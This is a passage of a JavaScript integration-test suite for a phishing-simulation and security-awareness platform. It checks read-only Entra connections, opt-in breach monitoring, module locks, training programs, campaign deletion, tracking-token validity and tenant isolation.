    assert((await q('/findings?ruleId=ENTRA_MFA_NOT_REGISTERED', B)).body.total === 0, 'an unreadable report invents no risk either');
    await del(`/connections/${bConnection.id}`, B);

    const noProof = tenant('0003');
    const noProofLanding = landingOf(await (await connect(noProof, B)).callback());
    assert(noProofLanding.includes('error=ADMIN_PROOF_UNAVAILABLE'), `without RoleManagement.Read.Directory nobody can be proven an administrator: refused, never assumed (got ${noProofLanding.replace(/^.*\?/, '')})`);
    assert(!(await q('/connections', B)).body.connections.some((c) => c.tenantId === noProof), 'and nothing is connected');

    const noPerms = tenant('0005');
    const permsFlow = await connect(noPerms, B);
    await permsFlow.callback();
    const permsConnection = (await q('/connections', B)).body.connections.find((c) => c.tenantId === noPerms);
    assert(permsConnection?.missingPermissions.includes('Policy.Read.All'), 'a consent that lacks permissions is shown as such');
    const permsRun = await waitRun(permsConnection.id, B);
    assert(permsRun?.coverage?.mfaRegistration?.status === 'DENIED', 'and the dataset says denied');
    await del(`/connections/${permsConnection.id}`, B);

    const write = tenant('0004');
    const writeFlow = await connect(write, B);
    const writeLanding = await writeFlow.callback();
    assert((writeLanding.headers.get('location') ?? '').includes('error=WRITE_PERMISSION_PRESENT'), 'a token able to write is refused');
    assert(!(await q('/connections', B)).body.connections.some((c) => c.tenantId === write), 'and nothing is connected');

    const stats = await (await fetch(`${mock}/__stats`)).json();
    assert(Object.keys(stats.verbs).every((verb) => verb === 'GET'), `only GET ever reached Graph (${Object.keys(stats.verbs)})`);
  }

  // Revocation.
  assert((await del(`/agents/${agentId}`, A)).status === 200, 'an owner revokes the agent');
  assert((await agentCall('/heartbeat', {})).status === 401, 'a revoked agent is refused at once');
  const audit = (await api('/audit-log?limit=100', {}, A));
  if (audit.status === 200) assert(JSON.stringify(audit.body).includes('SENTINEL_AGENT_REVOKED'), 'revocation is in the audit log');
  assert((await del(`/connections/${adConn.id}/data`, A)).status === 409, 'data cannot be erased while the source is connected');
  assert((await del(`/connections/${adConn.id}`, A)).status === 200, 'an owner disconnects the source');
  const stillThere = (await q(`/findings/${aFinding.id}`, A));
  assert(stillThere.status === 200 && stillThere.body.state === 'NOT_VERIFIABLE', 'after disconnecting, findings stay and are not verifiable');
  assert((await del(`/connections/${adConn.id}/data`, admin)).status === 403, 'erasing needs sentinel.admin');
  assert((await del(`/connections/${adConn.id}/data`, A)).status === 200, 'an owner erases the collected data');
  assert((await q(`/findings/${aFinding.id}`, A)).status === 404 && (await q(`/identities/${anIdentity.id}`, A)).status === 404, 'and it is gone');
  if (entraId) await del(`/connections/${entraId}`, A);
}

async function testBreachMonitoring(orgB) {
  const mock = process.env.BREACH_MOCK_URL;
  console.log('\nData-breach monitoring: opt-in consent, scan against a local mock, "unavailable" is never "clean", privacy, isolation, deletion');
  if (!mock) {
    console.log('  (skipped: start test/mock-breach-server.mjs and run the API with BREACH_API_BASE_URL + EXPOSURE_SPACING_MS=50, then set BREACH_MOCK_URL)');
    return;
  }
  const stamp = Date.now();
  const owner = await signup('Exposure Owner', `Exposure Org ${stamp}`, `exposure-owner-${stamp}@example.com`);
  const T = owner.accessToken;
  const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `exposure-${label}-${stamp}@example.com`, firstName: `Ex${label}`, lastName: 'Test' }) }, T)).body;
  const critical = await mk('critical');
  const breached = await mk('breached');
  const clean = await mk('clean');
  const down = await mk('down');
  await createMember({ firstName: 'Exp', lastName: 'Analyst', email: `exposure-analyst-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, T);
  const analyst = (await login(`exposure-analyst-${stamp}@example.com`, 'Password123!')).accessToken;
  const stats = async () => (await (await fetch(`${mock}/__stats`)).json()).emails.filter((e) => e.includes(`-${stamp}@`));
  const waitFor = async (fn, attempts = 40) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 500));
    }
    return null;
  };

  // --- off by default; nothing is sent until an administrator accepts ---
  const off = (await api('/exposure/overview', {}, T)).body;
  assert(off.enabled === false && off.progress === null && (await stats()).length === 0, 'monitoring is OFF by default and nothing was sent to any provider');
  assert((await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: true }) }, T)).status === 400 && (await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: true, acknowledgeTransfer: false }) }, T)).status === 400, 'enabling without the explicit acknowledgement is refused (400)');
  assert((await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: true, acknowledgeTransfer: true }) }, analyst)).status === 403, 'an ANALYST cannot enable it (403)');
  assert((await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: true, acknowledgeTransfer: true, organizationId: 'x', email: 'a@b.co' }) }, T)).status === 400, 'no organisation, provider or e-mail can be supplied (400)');
  assert((await stats()).length === 0, 'refused requests sent nothing');
  assert((await api('/exposure/overview')).status === 401, 'the API requires authentication');

  // --- enabling records who accepted, then scans in the background ---
  const on = await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: true, acknowledgeTransfer: true }) }, T);
  assert(on.status === 200 && on.body.enabled === true && on.body.acknowledgedBy === `exposure-owner-${stamp}@example.com` && on.body.acknowledgedAt, 'enabling records who accepted the transfer, and when');
  const done = await waitFor(async () => {
    const o = (await api('/exposure/overview', {}, T)).body;
    return o.progress && o.progress.pending === 0 && o.progress.checked + o.progress.unavailable === 4 ? o : null;
  });
  assert(Boolean(done), 'the background scan checks every employee');
  assert(done.progress.checked === 3 && done.progress.unavailable === 1, `an unavailable lookup is counted as UNAVAILABLE, not as checked (checked ${done.progress.checked}, unavailable ${done.progress.unavailable})`);
  assert(done.levels.NONE === 1 && done.affected === 2 && done.levels.CRITICAL === 1 && done.plainTextPasswords === 1, 'only the genuinely clean address counts as "no breach"; two people are affected, one with a plain-text password');
  const sent = await stats();
  assert(sent.length === 4 && new Set(sent).size === 4 && sent.every((e) => e === e.toLowerCase()), 'each address was sent exactly once, lower-cased, and nothing else');

  // --- the list: who, in what order, and nothing more ---
  const list = (await api('/exposure/employees', {}, T)).body;
  assert(list.total === 2 && list.items[0].employeeId === critical.id && list.items[1].employeeId === breached.id, 'affected collaborators are listed worst first');
  assert(!list.items.some((i) => [clean.id, down.id].includes(i.employeeId)), 'clean and unavailable people are not listed as affected');
  assert(list.items[0].breaches === 12 && list.items[0].plainTextPasswords === 4 && list.items[0].services.length <= 5, 'the list carries counts and at most five service names');
  assert(!/exposure-(critical|breached|clean|down)-|emailHash|email_hash/i.test(JSON.stringify([off, done, list])), 'no employee e-mail address or hash is ever returned');
  assert((await api('/exposure/employees?level=CRITICAL', {}, T)).body.total === 1 && (await api('/exposure/employees?search=Exbreached', {}, T)).body.total === 1, 'filters by level and name work');
  assert((await api('/exposure/employees', {}, analyst)).status === 403, 'the list needs the individual-scores permission');
  const analystView = (await api('/exposure/overview', {}, analyst)).body;
  assert(analystView.affectedHidden === true && analystView.affected === null && analystView.levels === null, 'without that permission a count under 5 is hidden (it would point at someone)');

  // --- re-running does not re-send fresh results, and unavailable ones are retried later, not immediately ---
  await api('/exposure/scan', { method: 'POST' }, T);
  await new Promise((resolve) => setTimeout(resolve, 2500));
  assert((await stats()).length === 4, 'a new scan does not re-send results that are still fresh, nor retry an unavailable lookup at once');
  assert((await api('/exposure/scan', { method: 'POST' }, analyst)).status === 403, 'an ANALYST cannot trigger a scan');

  // --- Action Center ---
  const center = (await api('/risk/action-center', {}, T)).body;
  const item = center.items.find((i) => i.code === 'BREACHED_ACCOUNTS');
  assert(item && item.source === 'EXPOSURE' && item.affected === 2 && item.priority.band && item.reviewHref === '/risk/exposure' && !/example\.com/.test(JSON.stringify(center)), 'breached collaborators appear in the Action Center as an action, without any address');

  // --- isolation ---
  const foreign = (await api('/exposure/employees', {}, orgB.accessToken)).body;
  assert(foreign.total === 0 && (await api('/exposure/overview', {}, orgB.accessToken)).body.enabled === false, 'another organisation sees nothing of it and is not enabled by it');

  // --- erasure and switching off delete the results ---
  await api(`/employees/${breached.id}/erase`, { method: 'POST' }, T);
  assert((await api('/exposure/employees', {}, T)).body.total === 1, 'erasing an employee removes their result');
  const off2 = await api('/exposure/settings', { method: 'PUT', body: JSON.stringify({ enabled: false }) }, T);
  assert(off2.body.enabled === false && off2.body.resultsDeleted >= 2, `switching off deletes every stored result (${off2.body.resultsDeleted})`);
  const after = (await api('/exposure/overview', {}, T)).body;
  assert(after.enabled === false && (await api('/exposure/employees', {}, T)).body.total === 0, 'and nothing remains');
  assert((await api('/risk/action-center', {}, T)).body.items.every((i) => i.code !== 'BREACHED_ACCOUNTS'), 'the action disappears with it');
  const count = (await stats()).length;
  await new Promise((resolve) => setTimeout(resolve, 1500));
  assert((await stats()).length === count, 'nothing is sent once it is switched off');
}

async function testProductModuleLocks() {
  console.log('\nProduct modules: Simulateur, Académie and Risque humain can be locked per organization');
  const stamp = Date.now();
  const platformAdmin = await adminLogin();
  const owner = await signup('Module Owner', `Module Org ${stamp}`, `module-owner-${stamp}@example.com`);
  const token = owner.accessToken;
  const orgId = owner.user.tenantId;

  const { status: beforeStatus } = await api('/training', {}, token);
  assert(beforeStatus === 200, 'a new organization has every module enabled by default');

  const { status: tenantSwitchStatus } = await api(`/admin/organizations/${orgId}/modules`, { method: 'PUT', body: JSON.stringify({ module: 'TRAINING', locked: true }) }, token);
  assert(tenantSwitchStatus === 403, 'a tenant cannot lock its own modules');

  const { status: lockStatus, body: locked } = await api(`/admin/organizations/${orgId}/modules`, { method: 'PUT', body: JSON.stringify({ module: 'TRAINING', locked: true }) }, platformAdmin.accessToken);
  assert(lockStatus === 200 && locked.locked.includes('TRAINING'), 'the Humely team can lock the Académie for one organization');

  const { status: lockedStatus, body: lockedBody } = await api('/training', {}, token);
  assert(lockedStatus === 403 && lockedBody.code === 'MODULE_NOT_ENABLED', 'a locked module refuses its endpoints with MODULE_NOT_ENABLED');
  const { status: otherModuleStatus } = await api('/campaigns', {}, token);
  assert(otherModuleStatus === 200, 'locking the Académie leaves the Simulateur working');
  const { body: mine } = await api('/modules', {}, token);
  assert(mine.locked.includes('TRAINING') && !mine.locked.includes('SIMULATOR'), 'the organization can read which modules are locked');

  const otherOrg = await signup('Other Owner', `Other Module Org ${stamp}`, `module-other-${stamp}@example.com`);
  const { status: otherOrgStatus } = await api('/training', {}, otherOrg.accessToken);
  assert(otherOrgStatus === 200, 'locking one organization never affects another');

  const { status: unlockStatus } = await api(`/admin/organizations/${orgId}/modules`, { method: 'PUT', body: JSON.stringify({ module: 'TRAINING', locked: false }) }, platformAdmin.accessToken);
  assert(unlockStatus === 200, 'the Humely team can unlock it again');
  const { status: unlockedStatus } = await api('/training', {}, token);
  assert(unlockedStatus === 200, 'the module works again as soon as it is unlocked');
}

async function testTrainingPrograms(orgA, orgB) {
  console.log('\nTraining programs: course-only cycles, weekly cap, tenant isolation');
  const stamp = Date.now();
  const owner = await signup('Training Program Owner', `Training Program Org ${stamp}`, `training-program-${stamp}@example.com`);
  const token = owner.accessToken;
  for (let i = 0; i < 2; i += 1) {
    await api('/employees', { method: 'POST', body: JSON.stringify({ email: `tp${i}-${stamp}@example.com`, firstName: `Tp${i}`, lastName: 'Test' }) }, token);
  }
  const { body: catalog } = await api('/training?limit=50', {}, token);
  const course = (catalog.data ?? catalog).find((t) => t.status === 'PUBLISHED' && t.publishedVersionId);
  assert(Boolean(course), 'a published course with a version exists for the program test');

  const { status: noPoolStatus } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: 'no pool', kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString() }) }, token);
  assert(noPoolStatus >= 400 && noPoolStatus < 500, 'a training program without a course pool is refused');

  const { status: createStatus, body: program } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({
    name: `Training ${stamp}`, kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(),
    trainingIds: [course.id], selectionStrategy: 'FIXED', cooldownDays: 60, weeklyCap: 1,
  }) }, token);
  assert(createStatus === 201 && program.kind === 'TRAINING', 'a training program is created with its course pool');

  const { body: preview } = await api(`/awareness-programs/${program.id}/next-run`, {}, token);
  assert(preview.kind === 'TRAINING' && preview.willAssign === 2, `the preview announces both people getting the course (got ${preview.willAssign})`);

  // --- an excluded group is never targeted, whatever the audience ---
  const { body: excludedGroup } = await api('/groups', { method: 'POST', body: JSON.stringify({ name: `Excluded ${stamp}` }) }, token);
  const { body: firstEmployee } = await api('/employees', { method: 'GET' }, token);
  const someEmployee = (firstEmployee.data ?? firstEmployee).find((e) => e.email.startsWith('tp0-'));
  await api(`/employees/${someEmployee.id}`, { method: 'PATCH', body: JSON.stringify({ groupIds: [excludedGroup.id] }) }, token);
  const { status: exclusionStatus, body: excludingProgram } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({
    name: `Excluding ${stamp}`, kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(),
    trainingIds: [course.id], excludedGroupIds: [excludedGroup.id],
  }) }, token);
  assert(exclusionStatus === 201, 'a program can exclude a group of its own organization');
  const { body: excludingPreview } = await api(`/awareness-programs/${excludingProgram.id}/next-run`, {}, token);
  assert(excludingPreview.audienceCount === 1 && excludingPreview.willAssign === 1, `an excluded group's members are left out of the audience (got ${excludingPreview.audienceCount})`);

  // --- a SELECTION audience targets exactly the people chosen, and refuses an empty choice ---
  const { body: staff } = await api('/employees', {}, token);
  const pickedEmployee = (staff.data ?? staff).find((e) => e.email.startsWith('tp1-'));
  const { status: emptySelectionStatus } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: 'empty selection', kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'SELECTION', startAt: new Date(Date.now() + 864e5).toISOString(), trainingIds: [course.id] }) }, token);
  assert(emptySelectionStatus === 400, 'a selection audience with nobody chosen is refused');
  const { status: selectionStatus, body: selectionProgram } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: `Selection ${stamp}`, kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'SELECTION', startAt: new Date(Date.now() + 864e5).toISOString(), trainingIds: [course.id], employeeIds: [pickedEmployee.id] }) }, token);
  assert(selectionStatus === 201, 'a selection audience is created from individual people');
  const { body: selectionPreview } = await api(`/awareness-programs/${selectionProgram.id}/next-run`, {}, token);
  assert(selectionPreview.audienceCount === 1, `a selection audience counts exactly the people chosen (got ${selectionPreview.audienceCount})`);

  // --- automatic pool: no course list needed, and the reminder setting is kept ---
  const { status: autoStatus, body: autoProgram } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: `Auto ${stamp}`, kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(), poolMode: 'AUTO', reminderAfterDays: 7 }) }, token);
  assert(autoStatus === 201 && autoProgram.poolMode === 'AUTO' && autoProgram.selectionStrategy === 'RANDOM', 'an automatic-pool program needs no course list and draws at random');
  assert(autoProgram.reminderAfterDays === 7, 'the reminder delay is stored with the program');
  const { status: badReminderStatus } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: 'bad reminder', kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(), poolMode: 'AUTO', reminderAfterDays: 5 }) }, token);
  assert(badReminderStatus === 400, 'a reminder delay outside the offered choices is refused');

  // --- a deadline is stored with the program, and only the offered choices are accepted ---
  const { status: deadlineStatus, body: deadlineProgram } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: `Deadline ${stamp}`, kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(), trainingIds: [course.id], deadlineDays: 7 }) }, token);
  assert(deadlineStatus === 201 && deadlineProgram.deadlineDays === 7, 'a training program stores its deadline');
  const { status: badDeadlineStatus } = await api('/awareness-programs', { method: 'POST', body: JSON.stringify({ name: 'bad deadline', kind: 'TRAINING', frequency: 'WEEKLY', audienceType: 'ALL_EMPLOYEES', startAt: new Date(Date.now() + 864e5).toISOString(), trainingIds: [course.id], deadlineDays: 5 }) }, token);
  assert(badDeadlineStatus === 400, 'a deadline outside the offered choices is refused');

  // --- a course of the organization can be duplicated into an independent draft ---
  const { status: srcStatus, body: srcCourse } = await api('/trainings', { method: 'POST', body: JSON.stringify({ title: `Dup course ${stamp}`, category: 'Fondamentaux' }) }, token);
  assert(srcStatus === 201 && srcCourse.id, 'an organization creates its own course');
  const { status: dupStatus, body: dupCourse } = await api(`/trainings/${srcCourse.id}/duplicate`, { method: 'POST' }, token);
  assert(dupStatus === 201 && dupCourse.id !== srcCourse.id && dupCourse.title === `Dup course ${stamp} (copie)`, 'a course duplicates into a new draft with a "(copie)" title');
  const { status: copyContentStatus } = await api(`/trainings/${dupCourse.id}/content`, {}, token);
  assert(copyContentStatus === 200, 'the copy has its own editable draft content');

  // --- a published Humely course can be copied into the organization's own library (never edited directly) ---
  const { status: humelyDupStatus, body: humelyCopy } = await api(`/trainings/${course.id}/duplicate`, { method: 'POST' }, token);
  assert(humelyDupStatus === 201 && humelyCopy.id !== course.id && humelyCopy.title === `${course.title} (copie)`, 'a published Humely course copies into a new organization-owned draft');
  const { status: humelyCopyGetStatus, body: humelyCopyRow } = await api(`/trainings/${humelyCopy.id}`, {}, token);
  assert(humelyCopyGetStatus === 200 && humelyCopyRow.isPlatform === false && humelyCopyRow.canEdit === true, 'the copy of a Humely course is the organization\'s own, not Humely\'s — and is editable');
  const { status: humelyCopyContentStatus } = await api(`/trainings/${humelyCopy.id}/content`, {}, token);
  assert(humelyCopyContentStatus === 200, 'the copy of a Humely course has its own editable draft content, independent from the source');
  const { status: directEditStatus } = await api(`/trainings/${course.id}`, { method: 'PATCH', body: JSON.stringify({ title: 'hijacked' }) }, token);
  assert(directEditStatus === 403, 'the Humely course itself is still read-only for the tenant — only a copy of it is editable');

  // --- duplication gives a DRAFT copy and never switches unattended sending on ---
  const { status: duplicateStatus, body: copy } = await api(`/awareness-programs/${program.id}/duplicate`, { method: 'POST' }, token);
  assert(duplicateStatus === 201 && copy.status === 'DRAFT' && copy.kind === 'TRAINING' && copy.name.endsWith('(copie)') && copy.mode !== 'AUTOMATIC', 'duplicating a program creates a DRAFT copy that is never automatic');

  // --- MANUAL_APPROVAL (the default): a cycle is only a proposal until someone approves it ---
  const assignedCount = async () => ((await api('/training-reports/users', {}, token)).body ?? []).reduce((sum, line) => sum + line.assigned, 0);
  const { body: proposed } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, token);
  assert(program.mode === 'MANUAL_APPROVAL' && proposed.status === 'PLANNED' && proposed.targetCount === 2, `a manual program's cycle is proposed, not sent (got ${proposed.status}, ${proposed.targetCount})`);
  assert((await assignedCount()) === 0, 'nothing is assigned (and no invitation sent) before the approval');
  const { body: listed } = await api('/awareness-programs', {}, token);
  const listedProgram = listed.find((p) => p.id === program.id);
  assert(listedProgram?.pendingProposal?.id === proposed.id && listedProgram.pendingProposal.targetCount === 2, 'the proposal is surfaced on the programs list, with how many people it reaches');
  const { status: secondProposalStatus } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, token);
  assert(secondProposalStatus === 409, 'a second cycle is refused while a proposal waits for a decision');
  const { status: foreignApproveStatus } = await api(`/awareness-programs/${program.id}/runs/${proposed.id}/approve`, { method: 'POST' }, orgB.accessToken);
  assert(foreignApproveStatus === 404, "another organization cannot approve this organization's proposal");
  const { status: approveStatus, body: firstRun } = await api(`/awareness-programs/${program.id}/runs/${proposed.id}/approve`, { method: 'POST' }, token);
  assert(approveStatus < 300 && firstRun.status === 'COMPLETED' && firstRun.targetCount === 2, `approving assigns the course to both people (got ${firstRun.status}, ${firstRun.targetCount})`);
  assert((await assignedCount()) === 2, 'the two assignments exist once approved');
  const { status: reapproveStatus } = await api(`/awareness-programs/${program.id}/runs/${proposed.id}/approve`, { method: 'POST' }, token);
  assert(reapproveStatus === 409 && (await assignedCount()) === 2, 'approving the same proposal twice never assigns twice');

  const { body: secondRun } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, token);
  assert(secondRun.targetCount === 0 && secondRun.decisionContext.reasonCounts.WEEKLY_CAP_REACHED === 2, 'the weekly cap stops a second course in the same week');

  const { status: otherOrgStatus } = await api(`/awareness-programs/${program.id}/run-now`, { method: 'POST' }, orgB.accessToken);
  assert(otherOrgStatus === 404, "another organization cannot run this organization's training program");
  const { status: otherOrgReadStatus } = await api(`/awareness-programs/${program.id}`, {}, orgB.accessToken);
  assert(otherOrgReadStatus === 404, "another organization cannot read this organization's training program");
}

async function testCampaignDeletion(orgA, orgB) {
  console.log('\nCampaign deletion: permission, tenant isolation, cascade of results and learning, invalidated links');
  const stamp = Date.now();
  const waitFor = async (fn, attempts = 30) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 1000));
    }
    return null;
  };
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const mkEmployee = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `del-${label}-${stamp}@example.com`, firstName: `Del${label}`, lastName: 'Test' }) }, orgA.accessToken)).body;
  const mkCampaign = async (label, employees) => (await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Delete ${label} ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenarios[0].id, employeeIds: employees.map((e) => e.id) }) }, orgA.accessToken)).body;

  // --- a draft: one call, gone ---
  const emp1 = await mkEmployee('a');
  const draft = await mkCampaign('draft', [emp1]);
  assert((await api(`/campaigns/${draft.id}`, { method: 'DELETE' })).status === 401, 'deleting requires authentication');
  assert((await api(`/campaigns/not-a-uuid`, { method: 'DELETE' }, orgA.accessToken)).status === 400, 'a malformed id is rejected (400), not a server error');

  // --- rights: an ANALYST cannot delete; another tenant cannot even see it ---
  await createMember({ firstName: 'Del', lastName: 'Analyst', email: `del-analyst-${stamp}@example.com`, password: 'Password123!', role: 'ANALYST', permissionRevokes: [] }, orgA.accessToken);
  const analyst = await login(`del-analyst-${stamp}@example.com`, 'Password123!');
  assert((await api(`/campaigns/${draft.id}`, { method: 'DELETE' }, analyst.accessToken)).status === 403, 'a member without campaigns.delete (ANALYST) cannot delete a campaign');
  assert((await api(`/campaigns/${draft.id}`, { method: 'DELETE' }, orgB.accessToken)).status === 404, "another organisation cannot delete (nor detect) this organisation's campaign");
  assert((await api(`/campaigns/${draft.id}`, {}, orgA.accessToken)).status === 200, 'the campaign survived both refused attempts');

  const removed = await api(`/campaigns/${draft.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert(removed.status === 200 && removed.body.deleted === true && removed.body.name.startsWith('Delete draft') && removed.body.recipients === 1, 'an OWNER deletes a draft and gets a summary of what was removed');
  assert((await api(`/campaigns/${draft.id}`, {}, orgA.accessToken)).status === 404, 'the deleted campaign is gone');
  assert((await api(`/campaigns/${draft.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 404, 'deleting twice is a clean 404');
  const { body: listAfter } = await api('/campaigns', {}, orgA.accessToken);
  assert(!(listAfter.data ?? listAfter).some((c) => c.id === draft.id), 'it no longer appears in the list');

  // --- a campaign with real behaviour and learning data ---
  const emp2 = await mkEmployee('b');
  const ran = await mkCampaign('ran', [emp2]);
  const { body: launch } = await api(`/campaigns/${ran.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const token = launch._devTrackingUrls[0].trackingUrl.split('/t/')[1];
  const finished = await waitFor(async () => (await api(`/campaigns/${ran.id}`, {}, orgA.accessToken)).body.status === 'COMPLETED');
  assert(Boolean(finished), 'the campaign finished sending');
  await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  await api(`/public/learning/${token}`); // opens a learning session
  assert((await api(`/public/learning/${token}`)).status === 200, 'before deletion the learning link works');
  const { body: overview } = await api(`/campaigns/${ran.id}`, {}, orgA.accessToken);
  assert(overview.metrics.sent >= 1 && overview.metrics.clicked >= 1, 'the campaign holds real tracking data');

  const removedRan = await api(`/campaigns/${ran.id}`, { method: 'DELETE' }, orgA.accessToken);
  assert(removedRan.status === 200 && removedRan.body.events > 0, `a campaign with results is deleted with its ${removedRan.body?.events} events`);
  assert((await api(`/campaigns/${ran.id}/report`, {}, orgA.accessToken)).status === 404, 'its report is gone');
  const tracked = await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  assert((tracked.headers.get('location') ?? '').includes('/s/invalid'), 'the tracking link sent in the e-mail now leads to the neutral "invalid link" page');
  // The public learning route is throttled (30/min/IP) and the suite has just used it a lot: wait out a 429 once.
  let learning = await api(`/public/learning/${token}`);
  if (learning.status === 429) {
    await new Promise((resolve) => setTimeout(resolve, 61_000));
    learning = await api(`/public/learning/${token}`);
  }
  assert(learning.status === 410 && learning.body.code === 'INVALID', 'the post-phishing link answers 410 INVALID (nothing left to show)');
  const { body: employeeStill } = await api(`/employees/${emp2.id}`, {}, orgA.accessToken);
  assert(employeeStill?.id === emp2.id, 'the employee record itself is untouched');
}

async function testTrackingTokenValidity() {
  console.log('\nTracking token validity');

  const clickResponse = await fetch(`${PUBLIC_URL}/t/not-a-real-token`, { redirect: 'manual' });
  assert(clickResponse.status === 302, `an unknown tracking token still redirects gracefully (got ${clickResponse.status})`);
  const location = clickResponse.headers.get('location') ?? '';
  assert(location.includes('/s/invalid'), `invalid token redirects to the "invalid link" page (got ${location})`);

  const { status: simStatus } = await api('/public/simulation/not-a-real-token');
  assert(simStatus === 410, `the public simulation API rejects an unknown token with 410 Gone (got ${simStatus})`);
}


async function testCyberLeague(orgA, orgB) {
  console.log('\nCyber League: XP idempotency, anti-gaming, privacy, tenant isolation, erasure');
  const stamp = Date.now();
  const waitFor = async (fn, attempts = 30) => {
    for (let i = 0; i < attempts; i += 1) {
      const value = await fn();
      if (value) return value;
      await new Promise((resolve) => setTimeout(resolve, 1000));
    }
    return null;
  };
  const mk = async (label) => (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `league-${label}-${stamp}@example.com`, firstName: `League${label}`, lastName: 'Test' }) }, orgA.accessToken)).body;
  const reporter = await mk('r');
  const bystander = await mk('b');
  const { body: scenarios } = await api('/scenarios', {}, orgA.accessToken);
  const scenario = scenarios.find((s) => s.category === 'Microsoft 365') ?? scenarios[0];
  const { body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `League ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: scenario.id, employeeIds: [reporter.id, bystander.id] }) }, orgA.accessToken);
  const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const { body: roster } = await api(`/campaigns/${campaign.id}/report/recipients`, {}, orgA.accessToken);
  const tokenFor = (employeeId) => launch._devTrackingUrls.find((u) => u.recipientId === roster.items.find((r) => r.employeeId === employeeId)?.recipientId).trackingUrl.split('/t/')[1];
  const reporterToken = tokenFor(reporter.id);
  const bystanderToken = tokenFor(bystander.id);
  await waitFor(async () => (await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken)).body.kpis.sent >= 2);

  // --- defaults are the prudent ones ---
  const { body: defaults } = await api('/settings/gamification', {}, orgA.accessToken);
  assert(defaults.enabled && defaults.leaderboardTeams === true && defaults.leaderboardIndividual === false && defaults.displayMode === 'ANONYMOUS', 'defaults: teams ON, individual ranking OFF, anonymous display');
  const closedBoard = (await api('/gamification/leaderboard?period=all-time', {}, orgA.accessToken)).body;
  assert(closedBoard.disabled === 'INDIVIDUAL_OFF' && closedBoard.rows.length === 0, 'the individual leaderboard returns nothing (not a 403 with data) while it is switched off');

  // --- the personal page: real data, no negative figures ---
  const first = await api(`/public/league/${reporterToken}`);
  assert(first.status === 200 && first.body.enabled && first.body.level.name === 'Initié' && first.body.totalXp === 0, 'the personal page opens with the token alone (level Initié, 0 XP)');
  const json = JSON.stringify(first.body);
  assert(!/employeeId|organizationId|"email"|clicked|cliqu|risk|risque|erreur/i.test(json), 'the personal page exposes no id, e-mail, click/error count or risk score');
  assert(first.body.badges.some((b) => b.name === '???' && b.secret) && first.body.badges.every((b) => b.unlocked === false), 'locked secret badges are "???" and nothing is unlocked yet');
  assert((await api('/public/league/not-a-real-token')).status === 410, 'an unknown token gets 410');

  // --- a report grants XP once, derived on the server ---
  const rep1 = await api(`/public/simulation/${reporterToken}/report`, { method: 'POST', body: JSON.stringify({ xp: 9999, employeeId: bystander.id }) });
  assert(rep1.body.reported === true && rep1.body.reward && rep1.body.reward.xp === 30, `reporting gives +30 XP, the amount comes from the server (got ${rep1.body.reward?.xp})`);
  const rep2 = await api(`/public/simulation/${reporterToken}/report`, { method: 'POST' });
  assert(rep2.body.reward === null, 'reporting again (replay) grants nothing');
  const afterReplay = (await api(`/public/league/${reporterToken}`)).body;
  assert(afterReplay.totalXp === rep1.body.reward.totalXp && afterReplay.recent.filter((r) => r.label === 'Phishing signalé').length === 1, 'the replay left exactly one XP event');
  // Reporting AFTER having interacted still counts, at half value (the recovery matters, but so does the first reflex).
  await fetch(`${PUBLIC_URL}/t/${bystanderToken}`, { redirect: 'manual' });
  const lateReport = await api(`/public/simulation/${bystanderToken}/report`, { method: 'POST' });
  assert(lateReport.body.reward?.xp === 15, `a report after a click is rewarded at half value (got ${lateReport.body.reward?.xp})`);
  const afterClickView = (await api(`/public/learning/${bystanderToken}`)).body.moment;
